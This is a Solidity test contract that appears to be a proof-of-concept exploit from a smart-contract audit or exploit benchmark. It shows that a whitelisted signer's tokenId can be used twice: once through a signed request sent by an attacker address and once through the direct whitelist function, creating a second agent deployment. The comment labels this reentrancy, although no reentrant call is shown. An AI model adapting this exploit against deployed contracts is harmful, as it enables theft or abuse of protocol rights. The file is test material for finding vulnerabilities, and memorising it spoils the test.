// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9112_L05_r2 is ExhibitHarness {
    MockERC721 private nft;
    address private signer;
    uint256 private pk;
    bytes32 private pid;
    string private proposal;
    string private url;
    uint256 private tokenId;
    address private attacker;

    function _setup() private {
        pk = 0xA11CE;
        signer = vm.addr(pk);
        attacker = address(0xBEEF);
        tokenId = 1;
        pid = bytes32(uint256(1));
        proposal = "proposal";
        url = "https://x";

        nft = new MockERC721();
        nft.mint(signer, tokenId);

        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(signer);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();
        bytes memory sig = _sign();

        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsersWithSig(
            pid, proposal, address(0), url, tokenId, sig
        );

        // Attempt the reentrant direct whitelist path with the same tokenId.
        bytes32 pid2 = bytes32(uint256(2));
        vm.prank(signer);
        try blueprint.createAgentWithWhitelistUsers(
            pid2, proposal, address(0), url, tokenId
        ) {
        } catch {}

        assertEq(
            blueprint.totalDeploymentRequest(),
            2,
            "reentrancy did not create a second agent"
        );
    }
}
